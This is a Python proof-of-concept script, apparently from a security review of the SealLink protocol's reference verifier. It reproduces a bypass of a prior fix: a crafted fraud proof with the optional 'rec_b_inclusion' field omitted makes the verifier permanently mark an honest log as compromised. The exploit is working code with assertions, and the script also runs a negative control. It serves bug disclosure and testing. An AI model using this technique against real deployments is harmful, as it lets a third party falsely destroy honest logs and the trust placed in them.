#!/usr/bin/env python3
"""PoC B-01 [BLOCKER]: D21-FIX-05 (R20-5 B-1) Bypass — Back-Dated 0x0b(role) + Omitted rec_b_inclusion
Still Lets Any Unprivileged Third Party Permanently Kill an Honest 0x14 Log (LOG_COMPROMISED).

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  tools/seallink_verifier.py:11269-11280 (_check_rec_sig_window) & :11311-11340 (_resolve_rec_b_height)

When an honest log operator follows the spec's prescribed key-compromise response — rotating
link.<role> from K1 -> K2 at h_break=749105 and embedding a back-dated 0x0b(role, h_c=749090) —
records validly introduced under K1 at h_intro=749100 (h_c <= h_intro < h_break) remain valid on
the log (cp_2 at h=749100), and subsequent checkpoints advance cleanly (cp_3 at h=749110 > h_break).

D21-FIX-05 added `max_break_inclusion_height` to prevent retroactively applying the h_break=749105
0x0b frame at h_intro=749100, and closed Mode 3 when cp_b=cp_2 (h_b=749100 < h_break).
HOWEVER, when an unprivileged third party submits Mode 3 fraud spanning cp_a=cp_1 (h_a=749095) to
cp_b=cp_3 (h_b=749110 > h_break) and simply OMITS the optional `rec_b_inclusion` field:
  1. `_resolve_rec_b_height` (line 11340) returns `h_hi_incl = h_b = 749110`.
  2. `_check_rec_sig_window` (lines 11269-11280) evaluates EVERY candidate introduction height
     `h_cand in {749095, 749105, 749110}` using `max_break_inclusion_height=h_hi_incl` (749110)
     instead of scoping break inclusion to `h_cand`!
  3. At h_cand=749095 (when K1 WAS active!), `verify_issuer_role_at_height` applies the FUTURE 0x0b
     confirmed at 749105 (because 749105 <= 749110) and returns CRED_ISSUER_CLOSED (conclusive).
  4. At h_cand=749105 and 749110 (after rotation to K2), it returns WIRE_SIGNATURE (conclusive).
  5. Result: `verify_log_fraud` returns ADMIT (fraud_proven=True) and writes a durable
     LOG_COMPROMISED closure to FencedJournal, permanently killing an honest log!

Runs with strict Draft 2020-12 JSON Schema validation (enforce_schemas=True, require_jsonschema=True).
Includes explicit POSITIVE EXPLOIT ASSERTION and NEGATIVE CONTROL.
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def build_scenario() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    tip_hash = bh(tip_h)

    k_own = kp("notary-owner")
    k_r1 = kp("notary-role-k1")
    k_r2 = kp("notary-role-k2")
    k_log0 = kp("log-seal-0")
    k_log1 = kp("log-seal-1")
    k_log2 = kp("log-seal-2")
    k_log3 = kp("log-seal-3")
    k_fund = kp("fund")

    fund_txid = h32("fund-tx")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outputs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        return {
            "txid": txid,
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "confirmations": tip_h - h + 1,
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": {str(o["vout"]): o for o in outputs},
        }

    txs: dict[str, Any] = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1000000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
    }

    # Honest notary id/notary1:
    #   h=748100: NAME_FIRSTUPDATE with link.notary = K1
    #   h=748200: clean self-update confirming K1
    #   h=749105: prescribed compromise response! Rotate link.notary K1 -> K2 + back-dated 0x0b(role, h_c=749090)
    reg_txid = h32("notary-reg")
    upd1_txid = h32("notary-upd1")
    brk_txid = h32("notary-0x0b-break")
    reg_op = {"txid": reg_txid, "vout": 0}

    val_k1 = {"link": {"notary": k_r1["xonly"]}}
    val_k2 = {"link": {"notary": k_r2["xonly"]}}
    val_k1_b = json.dumps(val_k1, separators=(",", ":"), sort_keys=True).encode()
    val_k2_b = json.dumps(val_k2, separators=(",", ":"), sort_keys=True).encode()

    brk_doc = {
        "type": "seallink-credential-break/1",
        "genesis": GENESIS,
        "issuer": {"name": "id/notary1", "registration": reg_op},
        "role": "notary",
        "compromised_policy": k_r1["role_pol"],
        "h_c": 749090,
        "name_input": {"txid": upd1_txid, "vout": 0},
    }
    brk_frame = sl.encode_opreturn(0x0B, sl.signing_digest(brk_doc).hex(), h_c=749090)

    out_reg_script = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_own["spk"]), name=b"id/notary1", rand=b"\x01" * 20, value=val_k1_b).hex()
    out_u1_script = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_own["spk"]), name=b"id/notary1", value=val_k1_b).hex()
    out_brk_script = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_own["spk"]), name=b"id/notary1", value=val_k2_b).hex()

    txs[reg_txid] = mk_tx(reg_txid, 748100, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_reg_script}], version=0x7100)
    txs[upd1_txid] = mk_tx(upd1_txid, 748200, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_u1_script}], version=0x7100)
    txs[brk_txid] = mk_tx(
        brk_txid,
        749105,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_brk_script},
            {"vout": 1, "value_sat": 0, "script_pubkey_hex": brk_frame.hex()},
        ],
        inputs=[{"prev_txid": upd1_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_own["cpk"]]}],
        version=0x7100,
    )

    updates = [
        {
            "op": "NAME_FIRSTUPDATE",
            "txid": reg_txid,
            "vout": 0,
            "confirmed_height": 748100,
            "block_hash": bh(748100),
            "output_script_hex": out_reg_script,
            "owner_policy": k_own["owner_pol"],
            "firstupdate_self_funded": True,
        },
        {
            "op": "NAME_UPDATE",
            "txid": upd1_txid,
            "vout": 0,
            "confirmed_height": 748200,
            "block_hash": bh(748200),
            "output_script_hex": out_u1_script,
            "owner_policy": k_own["owner_pol"],
            "prev_input": {"txid": reg_txid, "vout": 0, "witness_policy": k_own["owner_pol"], "sighash_bytes": [0x01]},
        },
        {
            "op": "NAME_UPDATE",
            "txid": brk_txid,
            "vout": 0,
            "confirmed_height": 749105,
            "block_hash": bh(749105),
            "output_script_hex": out_brk_script,
            "owner_policy": k_own["owner_pol"],
            "prev_input": {"txid": upd1_txid, "vout": 0, "witness_policy": k_own["owner_pol"], "sighash_bytes": [0x01]},
            "opreturn_hex": brk_frame.hex(),
        },
    ]

    # Genesis log seal outpoint
    gen_txid = h32("log-gen-tx")
    gen_op = {"txid": gen_txid, "vout": 0}
    txs[gen_txid] = mk_tx(gen_txid, 749000, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_log0["spk"]}])
    log_id = sl.compute_log_id("main", GENESIS, "notary", "id/notary1", reg_op, gen_op)

    issuer_k1 = {"name": "id/notary1", "registration": reg_op, "owner_policy": k_own["owner_pol"], "role_policy": k_r1["role_pol"]}
    issuer_k2 = {"name": "id/notary1", "registration": reg_op, "owner_policy": k_own["owner_pol"], "role_policy": k_r2["role_pol"]}

    # Honest record introduced at cp_2 (h=749100, BEFORE h_break=749105, signed by K1 while K1 was active!)
    act_payload = {
        "type": "seallink-notary/1",
        "network": "main",
        "genesis": GENESIS,
        "act_kind": "document-timestamp",
        "notary": issuer_k1,
        "target_sha256": h32("honest-doc"),
        "lifecycle": "log_tracked",
        "log_id": log_id,
        "details": {"note": "honest act before compromise rotation"},
    }
    act_env = sign_env(act_payload, k_r1)
    act_id = sl.object_id(act_payload)
    item_key = f"act:{act_id}|*"

    denial_payload = {
        "type": "seallink-log-revocation/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_k1,
        "denial_key": item_key,
        "state_seq": 1,
        "reason_code": "routine-update-before-break",
        "issued_at": block_times["749100"],
    }
    denial_env = sign_env(denial_payload, k_r1)
    denial_caddr = sl.content_addr(denial_env)

    smt_empty_kv: dict[str, str] = {}
    smt_with_d_kv: dict[str, str] = {item_key: denial_caddr}

    # cp_1 at h=749095 (seq=1, empty denials, signed by K1)
    cp1_txid = h32("cp1-tx")
    cp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_k1,
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": gen_op,
        "seq": 1,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.smt_root(smt_empty_kv),
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_log1["owner_pol"],
        "terminal": False,
    }
    cp1_env = sign_env(cp1_p, k_r1)
    cp1_sid = sl.checkpoint_state_id(cp1_p)
    txs[cp1_txid] = mk_tx(
        cp1_txid,
        749095,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_log1["spk"]},
        ],
        inputs=[{"prev_txid": gen_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_log0["cpk"]]}],
    )

    # cp_2 at h=749100 (seq=2, introduces honest K1 denial_env, signed by K1 — BEFORE h_break=749105!)
    cp2_txid = h32("cp2-tx")
    cp2_leaves = [sl.ckpt_leaf(1, cp1_sid)]
    cp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_k1,
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": {"txid": cp1_txid, "vout": 1},
        "prev_checkpoint_id": cp1_sid,
        "seq": 2,
        "batch_count": 1,
        "batch_root": sl.build_log_batch_root([denial_caddr])[0],
        "cumulative_entries_count": 1,
        "denials_root": sl.smt_root(smt_with_d_kv),
        "checkpoints_root": sl.rfc9162_mth(cp2_leaves).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_log2["owner_pol"],
        "terminal": False,
    }
    cp2_env = sign_env(cp2_p, k_r1)
    cp2_sid = sl.checkpoint_state_id(cp2_p)
    txs[cp2_txid] = mk_tx(
        cp2_txid,
        749100,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_log2["spk"]},
        ],
        inputs=[{"prev_txid": cp1_txid, "prev_vout": 1, "witness": [DUMMY_DER, k_log1["cpk"]]}],
    )

    # cp_3 at h=749110 (seq=3, AFTER h_break=749105, honestly signed by rotated K2, denials SMT still holds denial_env!)
    cp3_txid = h32("cp3-tx")
    cp3_leaves = [sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2_sid)]
    cp3_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": log_id,
        "role": "notary",
        "issuer": issuer_k2,
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": {"txid": cp2_txid, "vout": 1},
        "prev_checkpoint_id": cp2_sid,
        "seq": 3,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 1,
        "denials_root": sl.smt_root(smt_with_d_kv),
        "checkpoints_root": sl.rfc9162_mth(cp3_leaves).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_log3["owner_pol"],
        "terminal": False,
    }
    cp3_env = sign_env(cp3_p, k_r2)
    txs[cp3_txid] = mk_tx(
        cp3_txid,
        749110,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp3_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_log3["spk"]},
        ],
        inputs=[{"prev_txid": cp2_txid, "prev_vout": 1, "witness": [DUMMY_DER, k_log2["cpk"]]}],
    )

    # Link spent_by_txid on outpoints
    txs[gen_txid]["outputs"]["0"]["spent_by_txid"] = cp1_txid
    txs[cp1_txid]["outputs"]["1"]["spent_by_txid"] = cp2_txid
    txs[cp2_txid]["outputs"]["1"]["spent_by_txid"] = cp3_txid

    cv = ChainView(
        {
            "network": "main",
            "genesis": GENESIS,
            "tip_height": tip_h,
            "tip_hash": tip_hash,
            "tip_header_time": now,
            "tip_first_sight": now,
            "clock_watermark": now - 600,
            "best_header_height": tip_h,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "now": now,
            "observed_at": now,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": tip_h, "hash": tip_hash},
                "end": {"height": tip_h, "hash": tip_hash},
            },
            "comparison_peers": [{"peer": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
            "blocks": blocks,
            "block_times": block_times,
            "txs": txs,
            "names": {
                "id/notary1": {
                    "name": "id/notary1",
                    "registration": reg_op,
                    "owner_policy": k_own["owner_pol"],
                    "expires_in": 35000,
                    "history_truncated": False,
                    "updates": updates,
                }
            },
        }
    )

    return {
        "chain": cv,
        "log_id": log_id,
        "gen_op": gen_op,
        "item_key": item_key,
        "denial_env": denial_env,
        "smt_empty_kv": smt_empty_kv,
        "smt_with_d_kv": smt_with_d_kv,
        "cp1_env": cp1_env,
        "cp1_txid": cp1_txid,
        "cp1_sid": cp1_sid,
        "cp2_env": cp2_env,
        "cp2_txid": cp2_txid,
        "cp2_leaves": cp2_leaves,
        "cp3_env": cp3_env,
        "cp3_txid": cp3_txid,
        "cp3_leaves": cp3_leaves,
    }


def main() -> None:
    fx = build_scenario()
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    chain = fx["chain"]

    # Sanity check: the honest log checkpoint cp_3 ADMITs cleanly!
    res_cp3 = v.verify_log_checkpoint(fx["cp3_env"], fx["cp3_txid"], chain)
    assert res_cp3.verdict == "ADMIT", f"Honest cp_3 failed sanity check: {res_cp3}"

    # -------------------------------------------------------------------------
    # NEGATIVE CONTROL (D21-FIX-05 works when cp_b = cp_2 at h_b=749100 < h_break=749105)
    # -------------------------------------------------------------------------
    fraud_neg = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": fx["log_id"],
        "genesis_seal_outpoint": fx["gen_op"],
        "fraud_mode": "illegal_reversion",
        "cp_a": fx["cp1_env"],
        "cp_a_txid": fx["cp1_txid"],
        "cp_b": fx["cp2_env"],
        "cp_b_txid": fx["cp2_txid"],
        "checkpoints_proof": sl.rfc9162_inclusion_proof(fx["cp2_leaves"], 0),
        "smt_proof_a": sl.smt_prove(fx["smt_empty_kv"], fx["item_key"]),
        "smt_proof_b": sl.smt_prove(fx["smt_with_d_kv"], fx["item_key"]),
        "rec_b": fx["denial_env"],
    }
    j_neg = FencedJournal(h32("j-neg"), write_token=1, chain_scope=CHAIN_SCOPE)
    res_neg = v.verify_log_fraud(fraud_neg, chain, journal=j_neg)
    print(f"[NEGATIVE CONTROL] Mode 3 cp_1 -> cp_2 (h_b=749100 < h_break=749105): {res_neg.verdict} {res_neg.refusal_code} | closures={len(j_neg.closures)}")
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "CHAIN_FRAME_INVALID", f"Unexpected negative control result: {res_neg}"
    assert len(j_neg.closures) == 0

    # -------------------------------------------------------------------------
    # POSITIVE EXPLOIT: Mode 3 cp_1 -> cp_3 (h_b=749110 > h_break=749105) with OMITTED rec_b_inclusion!
    # Unprivileged third party uses ONLY public checkpoints cp_1, cp_3 and public denial_env
    # to permanently kill the honest log with durable LOG_COMPROMISED!
    # -------------------------------------------------------------------------
    fraud_exploit = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": fx["log_id"],
        "genesis_seal_outpoint": fx["gen_op"],
        "fraud_mode": "illegal_reversion",
        "cp_a": fx["cp1_env"],
        "cp_a_txid": fx["cp1_txid"],
        "cp_b": fx["cp3_env"],
        "cp_b_txid": fx["cp3_txid"],
        "checkpoints_proof": sl.rfc9162_inclusion_proof(fx["cp3_leaves"], 0),
        "smt_proof_a": sl.smt_prove(fx["smt_empty_kv"], fx["item_key"]),
        "smt_proof_b": sl.smt_prove(fx["smt_with_d_kv"], fx["item_key"]),
        "rec_b": fx["denial_env"],
        # rec_b_inclusion intentionally OMITTED (schema-optional)!
    }
    j_exp = FencedJournal(h32("j-exp"), write_token=1, chain_scope=CHAIN_SCOPE)
    res_exp = v.verify_log_fraud(fraud_exploit, chain, journal=j_exp)
    print(f"[POSITIVE EXPLOIT] Mode 3 cp_1 -> cp_3 (omitted rec_b_inclusion):      {res_exp.verdict} {res_exp.refusal_code} | fraud_proven={res_exp.details.get('fraud_proven')} | closures={len(j_exp.closures)}")
    assert res_exp.verdict == "ADMIT" and res_exp.details.get("fraud_proven") is True, f"Exploit failed to reproduce: {res_exp}"
    assert len(j_exp.closures) == 1

    # Confirm the honest log is now PERMANENTLY dead in FencedJournal (even honest cp_3 is refused LOG_COMPROMISED!)
    res_after = v.verify_log_checkpoint(fx["cp3_env"], fx["cp3_txid"], chain, journal=j_exp)
    print(f"[POST-EXPLOIT]     Honest cp_3 under poisoned journal:                {res_after.verdict} {res_after.refusal_code}")
    assert res_after.verdict == "REFUSE" and res_after.refusal_code == "LOG_COMPROMISED"
    print("B-01 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
